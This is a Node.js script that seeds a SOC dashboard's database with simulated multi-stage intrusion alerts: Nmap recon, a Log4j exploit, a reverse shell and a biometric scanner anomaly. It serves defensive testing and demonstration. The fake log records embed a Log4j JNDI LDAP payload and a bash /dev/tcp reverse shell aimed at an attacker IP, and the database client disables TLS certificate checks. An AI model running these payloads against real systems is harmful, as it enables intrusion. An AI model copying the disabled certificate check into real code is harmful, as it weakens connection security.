/**
 * SmartSOC - End-to-End Cyberattack & Active Defense Simulation Engine
 * 
 * Simulates a realistic multi-stage adversarial intrusion:
 * 1. Suricata IDS: Reconnaissance (Nmap port scan probe)
 * 2. Suricata IDS: Weaponized Web Exploitation (Log4j / JNDI LDAP payload)
 * 3. Wazuh EDR: Host Reverse Shell execution on Ubuntu victim
 * 4. IoT Hardware: Biometric anomaly / unauthorized scanner spoofing
 * 5. Correlates alerts into a MITRE ATT&CK Kill Chain sequence and an active SOC incident.
 */

import fs from "node:fs";
import path from "node:path";
import { Resolver, lookup } from "node:dns/promises";
import { createRequire } from "node:module";

const dbRequire = createRequire(path.resolve(process.cwd(), "lib/db/package.json"));
const pg = dbRequire("pg");

// 1. Load environment variables gracefully
const envPaths = [
  path.resolve(process.cwd(), ".env"),
  path.resolve(process.cwd(), "../../.env"),
  path.resolve(process.cwd(), "../.env"),
];

for (const p of envPaths) {
  if (fs.existsSync(p)) {
    if (typeof process.loadEnvFile === "function") {
      process.loadEnvFile(p);
    }
    break;
  }
}

const DATABASE_URL = process.env.DATABASE_URL;
if (!DATABASE_URL) {
  console.error("❌ ERROR: DATABASE_URL is not set in environment or .env file.");
  process.exit(1);
}

const ATTACKER_IP = "192.168.56.106";
const VICTIM_IP = "192.168.56.3";

async function createDatabaseClient() {
  const url = new URL(DATABASE_URL);
  let resolvedHost = url.hostname;

  try {
    await lookup(url.hostname);
  } catch {
    const resolver = new Resolver();
    resolver.setServers(["1.1.1.1", "8.8.8.8"]);
    try {
      const addrs = await resolver.resolve4(url.hostname);
      if (addrs && addrs[0]) {
        resolvedHost = addrs[0];
      }
    } catch {
      // Fallback to original hostname if resolver fails
    }
  }

  const client = new pg.Client({
    host: resolvedHost,
    port: Number(url.port || 5432),
    user: decodeURIComponent(url.username),
    password: decodeURIComponent(url.password),
    database: decodeURIComponent(url.pathname.slice(1)),
    ssl: {
      servername: url.hostname,
      rejectUnauthorized: false,
    },
  });

  await client.connect();
  return client;
}

async function main() {
  console.log("==================================================================");
  console.log("🚀 SMARTSOC END-TO-END ATTACK & INCIDENT SIMULATION ENGINE");
  console.log(`🎯 Attacker Node: kali-redteam-box (${ATTACKER_IP})`);
  console.log(`🛡️ Victim Server: ubuntu-victim-srv01 (${VICTIM_IP})`);
  console.log("==================================================================\n");

  const client = await createDatabaseClient();
  console.log("✅ Connected to SmartSOC PostgreSQL database.");

  try {
    const now = new Date();
    const isoNow = now.toISOString();

    // -------------------------------------------------------------
    // STAGE 1: Suricata IDS - Reconnaissance (Nmap User-Agent)
    // -------------------------------------------------------------
    console.log("\n[STAGE 1/4] 🔍 Launching Nmap Network Service Reconnaissance...");
    const rawLogStage1 = JSON.stringify({
      timestamp: isoNow,
      event_type: "alert",
      src_ip: ATTACKER_IP,
      src_port: 48210,
      dest_ip: VICTIM_IP,
      dest_port: 9200,
      proto: "TCP",
      alert: {
        signature: "ET SCAN Possible Nmap User-Agent Observed",
        category: "Web Application Attack",
        signature_id: 2024364,
        severity: 2,
      },
      http: {
        hostname: VICTIM_IP,
        http_port: 9200,
        url: "/_cluster/health",
        http_user_agent: "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
        http_method: "GET",
      },
    });

    const alert1Res = await client.query(
      `INSERT INTO alerts (title, description, severity, status, source, src_ip, dest_ip, dest_port, protocol, raw_log, created_at, updated_at)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $11)
       RETURNING id, title`,
      [
        "ET SCAN Possible Nmap User-Agent Observed",
        `Network reconnaissance probe detected from ${ATTACKER_IP} against target port 9200. Nmap NSE User-Agent signature identified.`,
        "high",
        "open",
        "suricata",
        ATTACKER_IP,
        VICTIM_IP,
        9200,
        "TCP",
        rawLogStage1,
        now,
      ]
    );
    const alert1Id = alert1Res.rows[0].id;

    await client.query(
      `INSERT INTO security_events (source, event_type, src_ip, dest_ip, dest_port, protocol, severity, description, raw_log, timestamp)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10)`,
      [
        "suricata",
        "nmap_recon",
        ATTACKER_IP,
        VICTIM_IP,
        9200,
        "TCP",
        "high",
        "Nmap Port Scan Observed",
        rawLogStage1,
        now,
      ]
    );
    console.log(`   ➔ Alert Created: [ID: ${alert1Id}] "${alert1Res.rows[0].title}" (Severity: HIGH)`);

    // -------------------------------------------------------------
    // STAGE 2: Suricata IDS - Exploitation (Log4j JNDI / RCE Probe)
    // -------------------------------------------------------------
    console.log("\n[STAGE 2/4] 💥 Executing Weaponized Web Exploit (Log4j / CVE-2021-44228)...");
    const rawLogStage2 = JSON.stringify({
      timestamp: isoNow,
      event_type: "alert",
      src_ip: ATTACKER_IP,
      src_port: 48214,
      dest_ip: VICTIM_IP,
      dest_port: 80,
      proto: "TCP",
      alert: {
        signature: "ET WEB_SERVER Possible CVE-2021-44228 Log4j JNDI LDAP Injection",
        category: "Attempted Administrator Privilege Gain",
        signature_id: 2034329,
        severity: 1,
      },
      http: {
        hostname: VICTIM_IP,
        url: "/api/login",
        http_method: "POST",
        headers: "X-Api-Version: ${jndi:ldap://" + ATTACKER_IP + ":1389/Exploit}",
      },
    });

    const alert2Res = await client.query(
      `INSERT INTO alerts (title, description, severity, status, source, src_ip, dest_ip, dest_port, protocol, raw_log, created_at, updated_at)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $11)
       RETURNING id, title`,
      [
        "ET WEB_SERVER Possible CVE-2021-44228 Log4j JNDI LDAP Injection",
        `Critical remote code execution attempt targeting web services on ${VICTIM_IP}. JNDI lookup string targeting rogue LDAP server on ${ATTACKER_IP}:1389.`,
        "critical",
        "escalated",
        "suricata",
        ATTACKER_IP,
        VICTIM_IP,
        80,
        "TCP",
        rawLogStage2,
        now,
      ]
    );
    const alert2Id = alert2Res.rows[0].id;

    await client.query(
      `INSERT INTO security_events (source, event_type, src_ip, dest_ip, dest_port, protocol, severity, description, raw_log, timestamp)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10)`,
      [
        "suricata",
        "exploit_attempt",
        ATTACKER_IP,
        VICTIM_IP,
        80,
        "TCP",
        "critical",
        "CVE-2021-44228 Log4j RCE Attempt",
        rawLogStage2,
        now,
      ]
    );
    console.log(`   ➔ Alert Created: [ID: ${alert2Id}] "${alert2Res.rows[0].title}" (Severity: CRITICAL)`);

    // -------------------------------------------------------------
    // STAGE 3: Wazuh EDR - Reverse Shell & Privilege Escalation
    // -------------------------------------------------------------
    console.log("\n[STAGE 3/4] 🛡️ Wazuh EDR Detecting Host Intrusion & Reverse Shell...");
    const rawLogStage3 = JSON.stringify({
      agent: { id: "001", name: "ubuntu-victim-srv01", ip: VICTIM_IP },
      rule: { id: "100201", level: 14, description: "Wazuh EDR: Reverse Shell Execution Detected (/bin/bash via port 4444)" },
      data: {
        command: "/bin/bash -i >& /dev/tcp/" + ATTACKER_IP + "/4444 0>&1",
        user: "www-data",
        target_user: "root",
        parent_process: "/usr/sbin/apache2",
      },
    });

    const alert3Res = await client.query(
      `INSERT INTO alerts (title, description, severity, status, source, src_ip, dest_ip, dest_port, protocol, raw_log, created_at, updated_at)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $11)
       RETURNING id, title`,
      [
        "Wazuh EDR: Interactive Reverse Shell Spawned (/bin/bash)",
        `Host intrusion detected on monitored endpoint ${VICTIM_IP}. Process '/bin/bash' established an outbound TCP connection to adversary ${ATTACKER_IP}:4444.`,
        "critical",
        "escalated",
        "wazuh",
        ATTACKER_IP,
        VICTIM_IP,
        4444,
        "TCP",
        rawLogStage3,
        now,
      ]
    );
    const alert3Id = alert3Res.rows[0].id;

    await client.query(
      `INSERT INTO security_events (source, event_type, src_ip, dest_ip, dest_port, protocol, severity, description, raw_log, timestamp)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10)`,
      [
        "wazuh",
        "edr_shell_detected",
        ATTACKER_IP,
        VICTIM_IP,
        4444,
        "TCP",
        "critical",
        "Reverse Shell Spawned (/bin/bash)",
        rawLogStage3,
        now,
      ]
    );
    console.log(`   ➔ Alert Created: [ID: ${alert3Id}] "${alert3Res.rows[0].title}" (Severity: CRITICAL)`);

    // -------------------------------------------------------------
    // STAGE 4: IoT Hardware - Mantra Biometric Scanner Anomaly
    // -------------------------------------------------------------
    console.log("\n[STAGE 4/4] 🖲️ Correlating Physical Biometric Scanner Anomaly...");
    const mfsRes = await client.query("SELECT id, name FROM iot_devices WHERE device_type = 'fingerprint_scanner' LIMIT 1");
    if (mfsRes.rows.length > 0) {
      const mfsDevice = mfsRes.rows[0];
      await client.query(
        `INSERT INTO iot_device_events (device_id, event_type, status, sanitized_message, metadata, timestamp)
         VALUES ($1, $2, $3, $4, $5, $6)`,
        [
          mfsDevice.id,
          "tamper_anomaly",
          "warning",
          "Repeated biometric authentication failure loop (Possible synthetic spoof attack)",
          JSON.stringify({
            reason: "Repeated biometric verification failures",
            consecutiveFailures: 5,
            adversaryIpDetectedOnSubnet: ATTACKER_IP,
            hardwareBridgePort: 8088,
          }),
          now,
        ]
      );
      console.log(`   ➔ Logged physical access anomaly on '${mfsDevice.name}' (ID: ${mfsDevice.id})`);
    }

    // -------------------------------------------------------------
    // STAGE 5: Multi-Stage MITRE ATT&CK Sequence Correlation
    // -------------------------------------------------------------
    console.log("\n[CORRELATION] 🧬 Generating Multi-Stage MITRE ATT&CK Sequence...");
    const seqNum = `SEQ-${Date.now().toString().slice(-6)}`;
    const tactics = JSON.stringify(["Reconnaissance", "Initial Access", "Execution", "Privilege Escalation"]);
    const techniques = JSON.stringify([
      "T1046 - Network Service Scanning",
      "T1190 - Exploit Public-Facing Application",
      "T1059 - Command and Scripting Interpreter",
      "T1068 - Exploitation for Privilege Escalation",
    ]);

    const seqRes = await client.query(
      `INSERT INTO attack_sequences (
         sequence_number, title, description, status, severity, risk_score, confidence,
         primary_src_ip, primary_dest_ip, mitre_tactics, mitre_techniques, started_at, last_seen_at
       )
       VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, $12)
       RETURNING id, sequence_number`,
      [
        seqNum,
        `Multi-Stage Intrusion: Kali (${ATTACKER_IP}) -> Ubuntu Victim (${VICTIM_IP})`,
        `Automated correlation detected multi-stage kill chain: Nmap reconnaissance transitioned to Log4j web exploitation and interactive reverse shell execution.`,
        "active",
        "critical",
        96,
        0.98,
        ATTACKER_IP,
        VICTIM_IP,
        tactics,
        techniques,
        now,
      ]
    );
    const seqId = seqRes.rows[0].id;

    // Link alerts to sequence
    await client.query(
      `INSERT INTO attack_sequence_alerts (sequence_id, alert_id, relationship_type)
       VALUES ($1, $2, 'reconnaissance'), ($1, $3, 'exploitation'), ($1, $4, 'command_and_control')`,
      [seqId, alert1Id, alert2Id, alert3Id]
    );
    console.log(`   ➔ Created Attack Sequence [${seqRes.rows[0].sequence_number}]: ID ${seqId} (Risk Score: 96/100)`);

    // -------------------------------------------------------------
    // STAGE 6: Incident Escalation & Response Preparation
    // -------------------------------------------------------------
    const incNum = `INC-${Date.now().toString().slice(-5)}`;
    const incRes = await client.query(
      `INSERT INTO incidents (incident_number, title, description, status, priority, alert_id, created_at, updated_at)
       VALUES ($1, $2, $3, $4, $5, $6, $7, $7)
       RETURNING id, incident_number`,
      [
        incNum,
        `CRITICAL: Host Compromise & Reverse Shell on ubuntu-victim-srv01`,
        `Adversary ${ATTACKER_IP} achieved active shell execution on ${VICTIM_IP}. Immediate firewall perimeter drop rule and host network isolation recommended.`,
        "open",
        "critical",
        alert3Id,
        now,
      ]
    );
    console.log(`   ➔ Created SOC Incident [${incRes.rows[0].incident_number}]: ID ${incRes.rows[0].id} (Priority: CRITICAL)`);

    console.log("\n==================================================================");
    console.log("🎉 ATTACK SIMULATION COMPLETED SUCCESSFULLY!");
    console.log("==================================================================");
    console.log("What just updated in your SmartSOC Platform:");
    console.log("  1. 🔔 Top Header Notification Bell: Alert count dynamically updated.");
    console.log("  2. 📈 Dashboard Timeline: Fresh incident spike registered in the current hour.");
    console.log("  3. 🚨 Alerts & Incidents: 3 new prioritized alerts and 1 critical incident live.");
    console.log("  4. 🛡️ Response (SOAR): Attacker 192.168.56.106 ready for instant 1-click firewall drop.");
    console.log("  5. 🧬 Attack Sequences: Kill chain reconstructed across MITRE ATT&CK tactics.\n");
  } finally {
    await client.end();
  }
}

main().catch((err) => {
  console.error("Simulation failed:", err);
  process.exit(1);
});
